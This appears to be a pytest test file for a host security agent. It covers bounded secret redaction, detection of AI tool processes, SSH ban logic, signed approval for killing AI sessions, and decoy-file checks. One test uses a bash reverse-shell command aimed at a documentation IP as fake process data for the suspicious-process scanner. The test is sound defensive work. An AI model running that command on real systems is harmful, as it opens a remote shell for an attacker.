"""2026.12.116: bounded redaction, AI classification by the program, bans from the journal only, and small items."""
import json
import os
import subprocess
import time
from unittest import mock

import pytest

import root_helper as h
from checks import ai as ai_module
from checks import approvals as ap
from checks import decoy, procfs, response, response_lock, security_suspicious
from checks.ai import AIChecks
from checks.redact import MAX_ARGV, redact, redact_argv, redact_bounded
from checks.security import SecurityChecks
from tests.test_signed_approvals import Keys

BEGIN = "-----BEGIN " + "PRIVATE KEY-----"
SECRET = "Zq9Xk2Lm7Pw4Rt8Yb3Nc6Vd1Fg5Hj0Ks2Ma4Qe7Ui9Op"


# ── 1. redaction is bounded ────────────────────────────────────────────────
@pytest.mark.parametrize("call", [
    lambda s: redact_argv(["claude"] + [s]),
    redact_bounded,
    redact,                                       # evidence redacts whole command outputs
])
def test_hostile_key_headers_are_cheap(call):
    text = BEGIN * 4000                           # 108 kB, what one unprivileged process can carry
    started = time.process_time()
    out = call(text)
    assert time.process_time() - started < 1.0
    assert "BEGIN PRIVATE KEY-----" + BEGIN not in out


def test_a_key_block_is_still_masked_with_another_begin_before_it():
    text = "%s x %s\n%s\n-----END PRIVATE KEY----- tail" % (BEGIN, BEGIN, SECRET)
    assert SECRET not in redact(text)


@pytest.mark.parametrize("before, value, after", [
    ("--password ", SECRET, ""),
    ("TOKEN=", SECRET, ""),
    ("https://user:", SECRET, "@example.org/x"),
    ("https://", SECRET, "@example.org/x"),
    ("Authorization: Bearer ", SECRET, ""),
    ("", "ghp_" + SECRET, ""),
    ("", "eyJ" + SECRET + "." + SECRET + "." + SECRET, ""),
    ("", SECRET, ""),
    ("export PASSWORD=\"", "correct horse " + SECRET + " staple", "\""),
    ("run --token '", "correct horse " + SECRET + " staple", "'"),
    (BEGIN + " ", SECRET, ""),
])
def test_a_secret_cut_at_the_limit_does_not_leak(before, value, after):
    whole = before + value + after
    for cut in range(1, len(whole), 3):           # the limit falls at every place of the secret
        head = "x " * ((MAX_ARGV - cut) // 2)
        head += " " * (MAX_ARGV - cut - len(head))
        out = redact_bounded(head + whole + " and more " * 10)
        tail = out[len(head):]
        for i in range(len(SECRET) - 5):
            assert SECRET[i:i + 6] not in tail, (cut, tail)
        assert "horse" not in tail, (cut, tail)


def test_redact_argv_reads_a_bounded_part_only():
    out = redact_argv(["claude", "-p", "word " * 100000])
    assert len(out) <= MAX_ARGV + 40 and out.startswith("claude -p word") and out.endswith("<truncated>")
    assert redact_argv(["a"] * 300000).endswith("<truncated>")
    assert redact_argv(["claude", "--api-key", "s" * 100000]) == "claude --api-key <redacted>"


def _fake_procs(monkeypatch, procs):
    """{pid: (uid, argv)} instead of /proc."""
    monkeypatch.setattr(procfs, "pids", lambda proc="/proc": [str(p) for p in procs])
    monkeypatch.setattr(procfs, "table", lambda timeout=60: {})
    monkeypatch.setattr(procfs, "uid", lambda pid: procs[int(pid)][0])

    def read(pid, name, proc="/proc"):
        argv = procs[int(pid)][1]
        if name == "cmdline":
            return "\0".join(argv) + "\0"
        if name == "comm":
            return os.path.basename(argv[0])[:15] + "\n"
        raise FileNotFoundError(name)
    monkeypatch.setattr(procfs, "read", read)


def test_one_account_cannot_make_the_ai_scan_expensive_or_hide_others(monkeypatch, agent):
    procs = {1000 + i: (4001, ["claude", BEGIN * 4000]) for i in range(120)}
    procs[5000] = (4002, ["claude", "-p", "hello"])
    _fake_procs(monkeypatch, procs)
    calls = []
    monkeypatch.setattr(ai_module, "redact_argv", lambda a: calls.append(1) or redact_argv(a))
    agent.config = {"checks": {"ai": {}}}
    sessions = agent._scan_proc()
    assert len(sessions) == ai_module.MAX_PER_USER + 1 and len(calls) == len(sessions)
    assert any(s["pid"] == 5000 for s in sessions) and agent._ai_omitted == 120 - ai_module.MAX_PER_USER
    procs.update({9000 + i: (6000 + i, ["claude"]) for i in range(500)})
    assert len(agent._scan_proc()) == ai_module.MAX_SESSIONS


def test_omitted_sessions_are_said(monkeypatch, agent):
    agent.config = {"checks": {"ai": {"monitor_sessions": True, "check_api_connections": False}}}
    agent.pending_metrics = {}
    _fake_procs(monkeypatch, {1000 + i: (4001, ["claude"]) for i in range(ai_module.MAX_PER_USER + 7)})
    event = agent.check_ai_sessions()[0]
    assert "more not inspected" in event["message"]
    assert agent.pending_metrics["ai_sessions"] == ai_module.MAX_PER_USER + 7


def test_the_suspicious_process_scan_redacts_a_bounded_number(monkeypatch, agent):
    shell = "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1"
    _fake_procs(monkeypatch, {1000 + i: (4001, ["bash", "-c", shell]) for i in range(200)})
    calls = []
    monkeypatch.setattr(security_suspicious, "redact_argv", lambda a: calls.append(1) or "x")
    agent.config = {}
    found = agent._scan_suspicious_processes()
    assert len(found) == 200 and len(calls) == security_suspicious.MAX_REDACTED


# ── 2. what is an AI process ───────────────────────────────────────────────
@pytest.mark.parametrize("comm, argv", [
    ("tail", ["tail", "-f", "/var/log/ollama"]),
    ("su", ["su", "-", "gemini"]),
    ("vim", ["vim", "mcp-server.md"]),
    ("tar", ["tar", "czf", "b.tgz", "ollama"]),
    ("less", ["less", "amp"]),
    ("sudo", ["sudo", "-u", "ollama", "id"]),
    ("grep", ["grep", "-r", "modelcontextprotocol", "."]),
    ("python3", ["python3", "/usr/bin/backup.py", "/srv/claude"]),
    ("python3", ["python3", "-m", "pip", "install", "mcp-server-git"]),
    ("python3", ["python3", "-c", "print(1)", "ollama"]),
    ("node", ["node", "/srv/app.js", "--log", "mcp-server.log"]),
    ("npm", ["npm", "install", "@modelcontextprotocol/sdk"]),
    ("bash", ["bash", "-c", "tail -f /var/log/ollama"]),
    ("java", ["java", "-jar", "/srv/app.jar", "--config", "mcp-server.yml"]),
    ("java", ["java", "-jar"]),
])
def test_arguments_do_not_make_an_ai_process(comm, argv):
    assert AIChecks()._classify(comm, argv) is None


@pytest.mark.parametrize("comm, argv, category", [
    ("MainThread", ["node", "--max-old-space-size=8192", "/usr/bin/gemini"], "cli"),
    ("node", ["node", "-r", "dotenv/config", "/usr/local/bin/claude.js"], "cli"),
    ("python3", ["python3", "-u", "-W", "ignore", "/usr/local/bin/aider"], "cli"),
    ("python3.11", ["/usr/bin/python3.11", "-m", "aider"], "cli"),
    ("python3", ["python3", "-m", "vllm.entrypoints.openai.api_server"], "runtime"),
    ("ollama", ["/usr/local/bin/ollama", "runner"], "runtime"),
    ("text-generation", ["text-generation-server", "serve"], "runtime"),
    ("python3", ["python3", "-m", "mcp_server_git"], "mcp"),
    ("node", ["node", "/srv/node_modules/.bin/mcp-server-filesystem", "/tmp"], "mcp"),
    ("uvx", ["uvx", "mcp-server-fetch"], "mcp"),
    ("uv", ["uv", "tool", "run", "mcp-server-git"], "mcp"),
    ("npm exec @model", ["npm exec @modelcontextprotocol/server-filesystem /srv"], "mcp"),
    ("mcp-server-git", ["/usr/bin/mcp-server-git"], "mcp"),
    ("java", ["java", "-Xmx1g", "-jar", "/srv/mcp-server.jar", "--stdio"], "mcp"),
    ("node", ["claude"], "cli"),                  # a process that renames itself
])
def test_the_program_and_the_interpreted_script_count(comm, argv, category):
    hit = AIChecks()._classify(comm, argv)
    assert hit and hit[0] == category


def test_the_executable_counts(monkeypatch):
    assert AIChecks()._classify("worker", ["worker"], "/usr/local/bin/ollama")[0] == "runtime"
    assert AIChecks()._classify("x", ["x"], "/usr/local/bin/ollama (deleted)")[0] == "runtime"


# ── 3. bans come from the journal only ─────────────────────────────────────
ATTACKER = "203.0.113.5"


def _lines(n=5):
    now = time.strftime("%b %d %H:%M:%S")
    return ["%s host sshd[%d]: Failed password for root from %s port 22 ssh2" % (now, i, ATTACKER) for i in range(n)]


def _auth_cfg(tmp_path, log, threshold=3, report=3):
    return {"checks": {"security": {
        "auth_failures": {"enabled": True, "threshold": report, "log_path": str(log)},
        "auto_response": {"mode": "execute", "undo_dir": str(tmp_path), "fail2ban_jails": ["j1"],
                          "playbooks": {"auth_failures_ban": {"mode": "execute", "threshold": threshold}}}}}}


def test_the_journal_is_asked_with_trusted_fields_only(agent):
    asked = []

    def run(cmd, **kw):
        asked.append(cmd)
        return subprocess.CompletedProcess(cmd, 0, "", "")
    agent.config = {"checks": {"security": {"auth_failures": {"enabled": True}}}}
    with mock.patch("checks.security_auth.subprocess.run", run), \
            mock.patch("checks.security_auth.AUTH_LOG_FILES", []):
        SecurityChecks.check_auth_failures(agent)
    assert asked
    for cmd in asked:
        assert {"_UID=0", "_COMM=sshd", "_COMM=sshd-session"} <= set(cmd), cmd


def test_a_log_file_is_reported_and_never_banned_from(agent, tmp_path, monkeypatch):
    log = tmp_path / "secure"
    log.write_text("\n".join(_lines()) + "\n")
    agent.hostname = "h"
    agent.config = _auth_cfg(tmp_path, log)
    ran = []
    monkeypatch.setattr(response, "apply_plan", lambda *a, **k: ran.append(a) or {})
    monkeypatch.setattr(agent, "_reverse_name", lambda a: "")
    with mock.patch("checks.security_auth.subprocess.run",
                    lambda cmd, **kw: subprocess.CompletedProcess(cmd, 0, "", "")):
        events = SecurityChecks.check_auth_failures(agent)
        assert agent.recent_failures({ATTACKER}) == {}          # what the root helper asks before it bans
    assert not ran
    assert [e["status"] for e in events] == ["WARNING"] and ATTACKER in events[0]["message"]
    assert "Not banned automatically" in events[0]["message"]


@pytest.mark.parametrize("age_hours, said", [(0, True), (5, False)], ids=["in the window", "old"])
def test_not_banned_counts_only_attempts_within_the_window(agent, tmp_path, age_hours, said):
    """A file keeps old lines: they must not hold the finding open for ever."""
    stamp = time.strftime("%b %d %H:%M:%S", time.localtime(time.time() - age_hours * 3600))
    log = tmp_path / "auth.log"
    log.write_text("".join("%s host sshd[%d]: Failed password for root from %s port 22 ssh2\n"
                           % (stamp, i, ATTACKER) for i in range(5)))
    agent.config = _auth_cfg(tmp_path, log, report=100)         # below the report threshold, above the playbook's
    agent.hostname = "host"
    run = lambda cmd, **kw: subprocess.CompletedProcess(cmd, 0, "", "")
    with mock.patch("checks.security_auth.subprocess.run", run):
        events = SecurityChecks.check_auth_failures(agent)
    assert any("Not banned automatically" in e["message"] for e in events) is said

def test_a_log_file_over_the_ban_threshold_only_is_still_reported(agent, tmp_path, monkeypatch):
    log = tmp_path / "secure"
    log.write_text("\n".join(_lines()) + "\n")
    agent.hostname = "h"
    agent.config = _auth_cfg(tmp_path, log, threshold=3, report=50)
    monkeypatch.setattr(agent, "_reverse_name", lambda a: "")
    with mock.patch("checks.security_auth.subprocess.run",
                    lambda cmd, **kw: subprocess.CompletedProcess(cmd, 0, "", "")):
        events = SecurityChecks.check_auth_failures(agent)
    assert [e["status"] for e in events] == ["WARNING"] and ATTACKER in events[0]["message"]


def test_the_journal_still_bans(agent, tmp_path, monkeypatch):
    agent.hostname = "h"
    agent.config = _auth_cfg(tmp_path, tmp_path / "none")
    plans = []
    monkeypatch.setattr(response, "apply_plan", lambda plan, *a, **k: plans.append(plan) or {})
    monkeypatch.setattr(response, "own_addresses", lambda: set())
    monkeypatch.setattr(response, "infra_addresses", lambda ttl=300: frozenset())
    monkeypatch.setattr(agent, "_reverse_name", lambda a: "")
    with mock.patch("checks.security_auth.subprocess.run",
                    lambda cmd, **kw: subprocess.CompletedProcess(cmd, 0, "\n".join(_lines()), "")):
        events = SecurityChecks.check_auth_failures(agent)
    assert plans and plans[0]["steps"][0]["ips"] == [ATTACKER]
    assert "Not banned automatically" not in events[-1]["message"]


# ── 4a. kill_ai and approval ───────────────────────────────────────────────
def _kill(tmp_path, key, approval=None, mode="require"):
    cfg = {"sentinel_api": {"hostname": "h"},
           "response": {"mode": "execute", "approval": {"mode": mode},
                        "playbooks": {"ai_processes": {"enabled": True, "mode": "execute"}}}}
    found = [{"pid": 4242, "user": "bob", "category": "cli", "tool": "Claude Code"},
             {"pid": 4343, "user": "eve", "category": "cli", "tool": "Claude Code"}]
    args = {"steps": [{"pid": 4242, "start_ticks": 7}, {"pid": 4343, "start_ticks": 7}], "grace": 0}
    if approval is not None:
        args["approval"] = approval
    ran = []
    with mock.patch.object(h, "_config", lambda: cfg), mock.patch.object(h, "OWN_DIR", str(tmp_path / "own")), \
            mock.patch.object(h, "_ai_sessions", lambda c: found), \
            mock.patch.object(ap, "APPROVAL_KEY", key), mock.patch.object(ap, "KEY_OWNER", os.geteuid()), \
            mock.patch.object(response, "_proc_start_ticks", lambda pid: 7), \
            mock.patch("checks.response_ai.apply_ai_plan",
                       lambda plan, rcfg, grace=None: ran.extend(s["pid"] for s in plan["steps"])
                       or {"executed": True, "steps": []}):
        out = h.handle(json.dumps({"op": "kill_ai", "args": args}).encode(), actions=True)
    assert out["ok"], out
    return out["data"], ran


def _sign(keys, **over):
    claims = {"kind": "ai", "trigger": "ai_processes", "account": "bob", "steps": ["kill_ai_process"]}
    claims.update(over)
    return keys.sign(**claims)


def test_kill_ai_needs_a_signed_approval_where_the_key_is_installed(tmp_path):
    keys = Keys(tmp_path / "keys")
    data, ran = _kill(tmp_path, keys.public)
    assert not data["executed"] and not ran and "approval" in data["refused"]
    data, ran = _kill(tmp_path, keys.public, approval=keys.sign())                 # an approval of a lock
    assert not ran and "another" in data["refused"]
    signed = _sign(keys)
    data, ran = _kill(tmp_path, keys.public, approval=signed)
    assert data["executed"] and ran == [4242]                                     # only the signed account
    data, ran = _kill(tmp_path, keys.public, approval=signed)
    assert not ran and "already used" in data["refused"]


def test_kill_ai_without_a_key_or_in_auto_mode_acts_as_before(tmp_path):
    data, ran = _kill(tmp_path, str(tmp_path / "none.pub"))
    assert ran == [4242, 4343] and "not verified" in data["approval"]
    keys = Keys(tmp_path / "keys")
    assert _kill(tmp_path, keys.public, mode="auto")[1] == [4242, 4343]


def test_the_agent_hands_the_signature_to_the_helper(monkeypatch):
    sent = []
    monkeypatch.setattr(os, "geteuid", lambda: 1000)
    monkeypatch.setattr(h, "ask", lambda op, **kw: sent.append(kw["args"]) or {"executed": True})
    plan = {"steps": [{"pid": 4242, "start_ticks": 7}], "approval": {"data": "d", "sig": "s"}}
    response.apply_ai_plan(plan, {"mode": "execute", "playbooks": {"ai_processes": {"mode": "execute"}}})
    assert sent[0]["approval"] == {"data": "d", "sig": "s"}


# ── 4b. backup of a large file ─────────────────────────────────────────────
def test_a_large_file_is_backed_up_whole(tmp_path):
    rc = tmp_path / ".bashrc"
    content = os.urandom(3 * 1024 * 1024 + 17)
    rc.write_bytes(content)
    bak, error = response_lock._lock_file(str(rc), "exit 1\n", "X", os.getuid())
    assert error is None
    with open(bak, "rb") as f:
        assert f.read() == content
    assert rc.read_bytes() == content + b"\nexit 1\n"


def test_a_file_too_large_to_back_up_is_not_locked(tmp_path, monkeypatch):
    monkeypatch.setattr(response_lock, "MAX_BACKUP", 1000)
    rc = tmp_path / ".bashrc"
    rc.write_bytes(b"x" * 1001)
    bak, error = response_lock._lock_file(str(rc), "exit 1\n", "X", os.getuid())
    assert bak is None and "too large" in error and rc.read_bytes() == b"x" * 1001
    assert os.listdir(str(tmp_path)) == [".bashrc"]


# ── 4c. the decoy asks the helper less often ───────────────────────────────
def _decoy_agent(agent, monkeypatch, answers, **cfg):
    asked, clock = [], [1000.0]
    monkeypatch.setattr(os, "geteuid", lambda: 1000)
    monkeypatch.setattr(h, "ask", lambda op, **kw: asked.append(clock[0]) or (answers.pop(0) if answers else []))
    monkeypatch.setattr(decoy.time, "monotonic", lambda: clock[0])
    agent.config = {"checks": {"decoy": cfg}}

    def cycle():
        clock[0] += 60
        return agent.check_decoy_file()
    return cycle, asked


def test_the_decoy_is_checked_every_few_minutes(agent, monkeypatch):
    cycle, asked = _decoy_agent(agent, monkeypatch, [])
    for _ in range(12):
        cycle()
    assert len(asked) == 3


def test_after_a_read_and_without_an_answer_the_next_cycle_asks_again(agent, monkeypatch):
    read = {"plugin": "agent_decoy_read", "target": "file", "status": "CRITICAL", "message": "m"}
    cycle, asked = _decoy_agent(agent, monkeypatch, [None, [read]])
    cycle()
    assert cycle() == [read]
    cycle()
    assert len(asked) == 3
    cycle()
    assert len(asked) == 3


def test_ignored_readers_keep_the_check_in_every_cycle(agent, monkeypatch):
    cycle, asked = _decoy_agent(agent, monkeypatch, [], ignore_exe=["/usr/bin/aide"])
    for _ in range(4):
        cycle()
    assert len(asked) == 4
